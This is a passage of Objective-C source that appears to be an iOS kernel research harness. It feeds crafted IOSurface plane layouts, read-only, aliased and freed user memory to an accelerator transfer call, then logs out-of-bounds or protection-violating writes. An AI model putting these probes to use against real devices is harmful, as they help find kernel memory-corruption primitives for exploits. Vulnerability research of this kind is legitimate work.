                    NSString *ordLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1r1=%@ p1Tail=%@%@",
                                         ordCases[ci].tag, ordSz, ordPl, (unsigned)ordKr,
                                         [runs componentsJoinedByString:@","], p0Tail, p1Head, p1Tail, extra];
                    [KPLog.shared append:ordLine];
                    [report appendFormat:@"%@\n", ordLine];
                    CFRelease(ordSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", ordCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, ordCases[ci].allocSz);
            }
            if (IOSurfaceLock(liveSurf, 0, NULL) == KERN_SUCCESS) {
                void *lb = IOSurfaceGetBaseAddress(liveSurf);
                if (lb) memset(lb, 0x5a, 64 * 64 * 4);
                IOSurfaceUnlock(liveSurf, 0, NULL);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_PostProtBoundary) {
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useUserPtr;
                BOOL protectPreCreateRO;
                BOOL protectPostCreateRO;
            } ppCases[6] = {
                { "h6_p1_edge",       128,   6, 128,   768, 16384,   384, 32768, NO,  NO,  NO  },
                { "h8_p1_edge",       128,   8, 128,  1024, 16384,   512, 32768, NO,  NO,  NO  },
                { "h10_p1_edge",      128,  10, 128,  1280, 16384,   640, 32768, NO,  NO,  NO  },
                { "bpr256_h16",       128,  16, 256,  4096, 16384,  2048, 32768, NO,  NO,  NO  },
                { "uptr_post_ro_pg2", 128, 128, 128, 16384, 24576,  8192, 49152, YES, NO,  YES },
                { "uptr_ro_pg2_in_rw",128, 128, 128, 16384, 16384,  8192, 49152, YES, YES, NO  }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", ppCases[ci].tag]];
                vm_address_t uPtr = 0;
                kern_return_t protKr = KERN_SUCCESS;
                if (ppCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, ppCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, ppCases[ci].allocSz);
                        if (ppCases[ci].protectPreCreateRO && ppCases[ci].allocSz >= 49152) {
                            protKr = vm_protect(mach_task_self(), uPtr + 32768, 16384, FALSE, VM_PROT_READ);
                        }
                    }
                }
                NSMutableDictionary *ppProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(ppCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(ppCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(ppCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ppCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(ppCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ppCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(ppCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ppCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(ppCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ppCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(ppCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(ppCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    ppProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef ppSurf = IOSurfaceCreate((__bridge CFDictionaryRef)ppProps);
                if (ppSurf) {
                    size_t ppSz = IOSurfaceGetAllocSize(ppSurf);
                    size_t ppPl = IOSurfaceGetPlaneCount(ppSurf);
                    if (!ppCases[ci].protectPreCreateRO && IOSurfaceLock(ppSurf, 0, NULL) == KERN_SUCCESS) {
                        void *pb = IOSurfaceGetBaseAddress(ppSurf);
                        if (pb && ppSz > 0) memset(pb, 0x11, ppSz);
                        IOSurfaceUnlock(ppSurf, 0, NULL);
                    }
                    if (uPtr && ppCases[ci].protectPostCreateRO && ppCases[ci].allocSz >= 49152) {
                        protKr = vm_protect(mach_task_self(), uPtr + 32768, 16384, FALSE, VM_PROT_READ);
                    }
                    kern_return_t ppKr = (kern_return_t)0xe00002c7;
                    @try { ppKr = fTransfer(accel, liveSurf, ppSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; ppKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (IOSurfaceLock(ppSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *pb = (const uint8_t *)IOSurfaceGetBaseAddress(ppSurf);
                        if (pb && ppSz > 0) {
                            runs = [self modifiedRunsInBuffer:pb length:ppSz];
                            for (size_t ti = ppCases[ci].p0Sz; ti < ppCases[ci].p0Sz + 16 && ti < ppSz; ti++) {
                                [p0Tail appendFormat:@"%02x", pb[ti]];
                            }
                            size_t p1End = ppCases[ci].p1Off + ppCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < ppSz; ti++) {
                                [p1Tail appendFormat:@"%02x", pb[ti]];
                            }
                        }
                        IOSurfaceUnlock(ppSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    if (uPtr) {
                        const uint8_t *ub = (const uint8_t *)uPtr;
                        size_t pg2Nz = 0;
                        for (size_t i = 32768; i < ppCases[ci].allocSz; i++) {
                            if (ub[i] != 0x11) pg2Nz++;
                        }
                        [extra appendFormat:@" prot=0x%x uptrPg2Nz=%zu(b32k=%02x%02x%02x%02x)",
                         (unsigned)protKr, pg2Nz, ub[32768], ub[32769], ub[32770], ub[32771]];
                    }
                    NSString *ppLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        ppCases[ci].tag, ppSz, ppPl, (unsigned)ppKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:ppLine];
                    [report appendFormat:@"%@\n", ppLine];
                    CFRelease(ppSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (prot=0x%x)", ppCases[ci].tag, (unsigned)protKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (uPtr) {
                    if ((ppCases[ci].protectPreCreateRO || ppCases[ci].protectPostCreateRO) && ppCases[ci].allocSz >= 49152) {
                        vm_protect(mach_task_self(), uPtr + 32768, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                    }
                    vm_deallocate(mach_task_self(), uPtr, ppCases[ci].allocSz);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_MinHeightAndStride) {
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useUserPtr;
                size_t roOffset;
            } mhCases[6] = {
                { "h12_p1_edge",       128,  12, 128,  1536, 16384,   768, 32768, NO,  SIZE_MAX },
                { "h14_p1_edge",       128,  14, 128,  1792, 16384,   896, 32768, NO,  SIZE_MAX },
                { "bpr192_h16",        128,  16, 192,  3072, 16384,  1536, 32768, NO,  SIZE_MAX },
                { "bpr256_h16_detail", 128,  16, 256,  4096, 16384,  2048, 32768, NO,  SIZE_MAX },
                { "uptr_post_ro_p1",   128, 128, 128, 16384, 24576,  8192, 49152, YES, 16384    },
                { "uptr_post_ro_32k",  128, 128, 128, 16384, 32768,  8192, 65536, YES, 32768    }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", mhCases[ci].tag]];
                vm_address_t uPtr = 0;
                kern_return_t protKr = KERN_SUCCESS;
                if (mhCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, mhCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, mhCases[ci].allocSz);
                    }
                }
                NSMutableDictionary *mhProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(mhCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(mhCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(mhCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(mhCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(mhCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(mhCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(mhCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(mhCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(mhCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(mhCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(mhCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(mhCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    mhProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef mhSurf = IOSurfaceCreate((__bridge CFDictionaryRef)mhProps);
                if (mhSurf) {
                    size_t mhSz = IOSurfaceGetAllocSize(mhSurf);
                    size_t mhPl = IOSurfaceGetPlaneCount(mhSurf);
                    if (IOSurfaceLock(mhSurf, 0, NULL) == KERN_SUCCESS) {
                        void *mb = IOSurfaceGetBaseAddress(mhSurf);
                        if (mb && mhSz > 0) memset(mb, 0x11, mhSz);
                        IOSurfaceUnlock(mhSurf, 0, NULL);
                    }
                    if (uPtr && mhCases[ci].roOffset != SIZE_MAX && mhCases[ci].roOffset + 16384 <= mhCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + mhCases[ci].roOffset, 16384, FALSE, VM_PROT_READ);
                    }
                    kern_return_t mhKr = (kern_return_t)0xe00002c7;
                    @try { mhKr = fTransfer(accel, liveSurf, mhSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; mhKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (IOSurfaceLock(mhSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *mb = (const uint8_t *)IOSurfaceGetBaseAddress(mhSurf);
                        if (mb && mhSz > 0) {
                            runs = [self modifiedRunsInBuffer:mb length:mhSz];
                            for (size_t ti = mhCases[ci].p0Sz; ti < mhCases[ci].p0Sz + 16 && ti < mhSz; ti++) {
                                [p0Tail appendFormat:@"%02x", mb[ti]];
                            }
                            size_t p1End = mhCases[ci].p1Off + mhCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < mhSz; ti++) {
                                [p1Tail appendFormat:@"%02x", mb[ti]];
                            }
                            if (mhCases[ci].bpr > (size_t)mhCases[ci].width && mhSz >= 4096) {
                                size_t r15Px = 0, r15Pad = 0;
                                size_t r15Base = 15 * mhCases[ci].bpr;
                                for (size_t i = 0; i < (size_t)mhCases[ci].width && r15Base + i < mhSz; i++) {
                                    if (mb[r15Base + i] != 0x11) r15Px++;
                                }
                                for (size_t i = (size_t)mhCases[ci].width; i < mhCases[ci].bpr && r15Base + i < mhSz; i++) {
                                    if (mb[r15Base + i] != 0x11) r15Pad++;
                                }
                                [extra appendFormat:@" r15=(px:%zu,pad:%zu)", r15Px, r15Pad];
                            }
                        }
                        IOSurfaceUnlock(mhSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    if (uPtr) {
                        const uint8_t *ub = (const uint8_t *)uPtr;
                        size_t pgRoNz = 0;
                        size_t startOff = (mhCases[ci].roOffset != SIZE_MAX) ? mhCases[ci].roOffset : 32768;
                        for (size_t i = startOff; i < startOff + 16384 && i < mhCases[ci].allocSz; i++) {
                            if (ub[i] != 0x11) pgRoNz++;
                        }
                        [extra appendFormat:@" prot=0x%x roPgNz=%zu(b0=%02x%02x%02x%02x)",
                         (unsigned)protKr, pgRoNz, ub[startOff], ub[startOff + 1], ub[startOff + 2], ub[startOff + 3]];
                    }
                    NSString *mhLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        mhCases[ci].tag, mhSz, mhPl, (unsigned)mhKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:mhLine];
                    [report appendFormat:@"%@\n", mhLine];
                    CFRelease(mhSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (prot=0x%x)", mhCases[ci].tag, (unsigned)protKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (uPtr) {
                    if (mhCases[ci].roOffset != SIZE_MAX && mhCases[ci].roOffset + 16384 <= mhCases[ci].allocSz) {
                        vm_protect(mach_task_self(), uPtr + mhCases[ci].roOffset, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                    }
                    vm_deallocate(mach_task_self(), uPtr, mhCases[ci].allocSz);
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_StrideAndAlias) {
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useUserPtr;
                int aliasKind; // 0=none, 1=CoW(copy=YES), 2=Share(copy=NO, alias page2 RO)
            } saCases[6] = {
                { "h15_p1_edge",    128,  15, 128, 1920, 16384,  960, 32768, NO,  0 },
                { "bpr160_h16",     128,  16, 160, 2560, 16384, 1280, 32768, NO,  0 },
                { "bpr224_h16",     128,  16, 224, 3584, 16384, 1792, 32768, NO,  0 },
                { "w512_h16_b512",  512,  16, 512, 8192, 16384, 4096, 32768, NO,  0 },
                { "uptr_cow_alias", 128, 128, 128,16384, 24576, 8192, 49152, YES, 1 },
                { "uptr_sh_ro_al",  128, 128, 128,16384, 24576, 8192, 49152, YES, 2 }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", saCases[ci].tag]];
                vm_address_t uPtr = 0;
                vm_address_t aliasPtr = 0;
                kern_return_t remapKr = KERN_SUCCESS;
                kern_return_t protKr = KERN_SUCCESS;
                if (saCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, saCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, saCases[ci].allocSz);
                        if (saCases[ci].aliasKind > 0) {
                            vm_prot_t curP = VM_PROT_NONE, maxP = VM_PROT_NONE;
                            boolean_t isCopy = (saCases[ci].aliasKind == 1) ? TRUE : FALSE;
                            remapKr = vm_remap(mach_task_self(), &aliasPtr, saCases[ci].allocSz, 0, VM_FLAGS_ANYWHERE,
                                               mach_task_self(), uPtr, isCopy, &curP, &maxP,
                                               isCopy ? VM_INHERIT_COPY : VM_INHERIT_SHARE);
                            if (remapKr != KERN_SUCCESS) aliasPtr = 0;
                            if (aliasPtr && saCases[ci].aliasKind == 2 && saCases[ci].allocSz >= 49152) {
                                protKr = vm_protect(mach_task_self(), aliasPtr + 32768, 16384, FALSE, VM_PROT_READ);
                            }
                        }
                    }
                }
                NSMutableDictionary *saProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(saCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(saCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(saCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(saCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(saCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(saCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(saCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(saCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(saCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(saCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(saCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(saCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    saProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef saSurf = IOSurfaceCreate((__bridge CFDictionaryRef)saProps);
                if (saSurf) {
                    size_t saSz = IOSurfaceGetAllocSize(saSurf);
                    size_t saPl = IOSurfaceGetPlaneCount(saSurf);
                    if (IOSurfaceLock(saSurf, 0, NULL) == KERN_SUCCESS) {
                        void *sb = IOSurfaceGetBaseAddress(saSurf);
                        if (sb && saSz > 0) memset(sb, 0x11, saSz);
                        IOSurfaceUnlock(saSurf, 0, NULL);
                    }
                    kern_return_t saKr = (kern_return_t)0xe00002c7;
                    @try { saKr = fTransfer(accel, liveSurf, saSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; saKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (IOSurfaceLock(saSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *sb = (const uint8_t *)IOSurfaceGetBaseAddress(saSurf);
                        if (sb && saSz > 0) {
                            runs = [self modifiedRunsInBuffer:sb length:saSz];
                            for (size_t ti = saCases[ci].p0Sz; ti < saCases[ci].p0Sz + 16 && ti < saSz; ti++) {
                                [p0Tail appendFormat:@"%02x", sb[ti]];
                            }
                            size_t p1End = saCases[ci].p1Off + saCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < saSz; ti++) {
                                [p1Tail appendFormat:@"%02x", sb[ti]];
                            }
                        }
                        IOSurfaceUnlock(saSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    if (uPtr) {
                        const uint8_t *ub = (const uint8_t *)uPtr;
                        size_t uPg2Nz = 0;
                        for (size_t i = 32768; i < saCases[ci].allocSz; i++) {
                            if (ub[i] != 0x11) uPg2Nz++;
                        }
                        size_t alPg2Nz = 0;
                        uint8_t alB0 = 0x11, alB1 = 0x11, alB2 = 0x11, alB3 = 0x11;
                        if (aliasPtr) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            for (size_t i = 32768; i < saCases[ci].allocSz; i++) {
                                if (ab[i] != 0x11) alPg2Nz++;
                            }
                            alB0 = ab[32768]; alB1 = ab[32769]; alB2 = ab[32770]; alB3 = ab[32771];
                        }
                        [extra appendFormat:@" rm=0x%x prot=0x%x uPg2=%zu alPg2=%zu(b0=%02x%02x%02x%02x)",
                         (unsigned)remapKr, (unsigned)protKr, uPg2Nz, alPg2Nz, alB0, alB1, alB2, alB3];
                    }
                    NSString *saLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        saCases[ci].tag, saSz, saPl, (unsigned)saKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:saLine];
                    [report appendFormat:@"%@\n", saLine];
                    CFRelease(saSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (rm=0x%x prot=0x%x)",
                                         saCases[ci].tag, (unsigned)remapKr, (unsigned)protKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (aliasPtr) {
                    if (saCases[ci].aliasKind == 2 && saCases[ci].allocSz >= 49152) {
                        vm_protect(mach_task_self(), aliasPtr + 32768, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                    }
                    vm_deallocate(mach_task_self(), aliasPtr, saCases[ci].allocSz);
                }
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, saCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_WidthMinAndAliasLifecycle) {
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useUserPtr;
                int aliasMode; // 0=none, 1=share+deallocate uPtr before transfer, 2=compare base vs uPtr
            } waCases[6] = {
                { "w32_h16_b128",  32,  16, 128,   512, 16384,  256, 32768, NO,  0 },
                { "w64_h16_b64",   64,  16,  64,  1024, 16384,  512, 32768, NO,  0 },
                { "w128_h17_b128",128,  17, 128,  2176, 16384, 1088, 32768, NO,  0 },
                { "w130_h16_b132",130,  16, 132,  2112, 16384, 1056, 32768, NO,  0 },
                { "uptr_unmap_al",128, 128, 128, 16384, 24576, 8192, 49152, YES, 1 },
                { "uptr_base_cmp",128, 128, 128, 16384, 24576, 8192, 49152, YES, 2 }
            };
            for (size_t ci = 0; ci < 6; ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", waCases[ci].tag]];
                vm_address_t uPtr = 0;
                vm_address_t aliasPtr = 0;
                kern_return_t remapKr = KERN_SUCCESS;
                kern_return_t deallocKr = KERN_SUCCESS;
                BOOL uPtrUnmapped = NO;
                if (waCases[ci].useUserPtr) {
                    if (vm_allocate(mach_task_self(), &uPtr, waCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, waCases[ci].allocSz);
                        if (waCases[ci].aliasMode == 1) {
                            vm_prot_t curP = VM_PROT_NONE, maxP = VM_PROT_NONE;
                            remapKr = vm_remap(mach_task_self(), &aliasPtr, waCases[ci].allocSz, 0, VM_FLAGS_ANYWHERE,
                                               mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                            if (remapKr != KERN_SUCCESS) aliasPtr = 0;
                        }
                    }
                }
                NSMutableDictionary *waProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(waCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(waCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(waCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(waCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(waCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(waCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(waCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(waCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(waCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(waCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(waCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(waCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    waProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef waSurf = IOSurfaceCreate((__bridge CFDictionaryRef)waProps);
                if (waSurf) {
                    size_t waSz = IOSurfaceGetAllocSize(waSurf);
                    size_t waPl = IOSurfaceGetPlaneCount(waSurf);
                    uintptr_t surfBaseAddr = 0;
                    if (IOSurfaceLock(waSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(waSurf);
                        surfBaseAddr = (uintptr_t)wb;
                        if (wb && waSz > 0) memset(wb, 0x11, waSz);
                        IOSurfaceUnlock(waSurf, 0, NULL);
                    }
                    if (waCases[ci].aliasMode == 1 && uPtr && aliasPtr) {
                        deallocKr = vm_deallocate(mach_task_self(), uPtr, waCases[ci].allocSz);
                        if (deallocKr == KERN_SUCCESS) uPtrUnmapped = YES;
                    }
                    kern_return_t waKr = (kern_return_t)0xe00002c7;
                    @try { waKr = fTransfer(accel, liveSurf, waSurf, NULL, NULL, NULL, NULL); }
                    @catch (NSException *ex) { (void)ex; waKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (uPtrUnmapped) {
                        if (aliasPtr) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:waCases[ci].allocSz];
                            for (size_t ti = waCases[ci].p0Sz; ti < waCases[ci].p0Sz + 16 && ti < waCases[ci].allocSz; ti++) {
                                [p0Tail appendFormat:@"%02x", ab[ti]];
                            }
                            size_t p1End = waCases[ci].p1Off + waCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < waCases[ci].allocSz; ti++) {
                                [p1Tail appendFormat:@"%02x", ab[ti]];
                            }
                            size_t alPg2Nz = 0;
                            for (size_t i = 32768; i < waCases[ci].allocSz; i++) {
                                if (ab[i] != 0x11) alPg2Nz++;
                            }
                            [extra appendFormat:@" rm=0x%x dealloc=0x%x baseEq=%d alPg2=%zu(b0=%02x%02x%02x%02x)",
                             (unsigned)remapKr, (unsigned)deallocKr, (surfBaseAddr == (uintptr_t)uPtr) ? 1 : 0,
                             alPg2Nz, ab[32768], ab[32769], ab[32770], ab[32771]];
                        }
                    } else {
                        if (IOSurfaceLock(waSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(waSurf);
                            if (wb && waSz > 0) {
                                runs = [self modifiedRunsInBuffer:wb length:waSz];
                                for (size_t ti = waCases[ci].p0Sz; ti < waCases[ci].p0Sz + 16 && ti < waSz; ti++) {
                                    [p0Tail appendFormat:@"%02x", wb[ti]];
                                }
                                size_t p1End = waCases[ci].p1Off + waCases[ci].p1Sz;
                                for (size_t ti = p1End; ti < p1End + 16 && ti < waSz; ti++) {
                                    [p1Tail appendFormat:@"%02x", wb[ti]];
                                }
                            }
                            IOSurfaceUnlock(waSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                        if (uPtr && waCases[ci].aliasMode == 2) {
                            const uint8_t *ub = (const uint8_t *)uPtr;
                            size_t uPg2Nz = 0;
                            for (size_t i = 32768; i < waCases[ci].allocSz; i++) {
                                if (ub[i] != 0x11) uPg2Nz++;
                            }
                            [extra appendFormat:@" baseEq=%d uPg2=%zu(b0=%02x%02x%02x%02x)",
                             (surfBaseAddr == (uintptr_t)uPtr) ? 1 : 0,
                             uPg2Nz, ub[32768], ub[32769], ub[32770], ub[32771]];
                        }
                    }
                    NSString *waLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        waCases[ci].tag, waSz, waPl, (unsigned)waKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:waLine];
                    [report appendFormat:@"%@\n", waLine];
                    CFRelease(waSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (rm=0x%x)", waCases[ci].tag, (unsigned)remapKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, waCases[ci].allocSz);
                if (uPtr && !uPtrUnmapped) vm_deallocate(mach_task_self(), uPtr, waCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_WidthEdgeAndAliasRelease) {
            struct {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useUserPtr;
                int aliasMode; // 0=none, 1=share+RO+dealloc uPtr, 2=share+dealloc+recheck IOSurfaceLock
            } weCases[6] = {
                { "w48_h16_b128",  48,  16, 128,   768, 16384,  384, 32768, NO,  0 },
                { "w62_h16_b128",  62,  16, 128,   992, 16384,  496, 32768, NO,  0 },
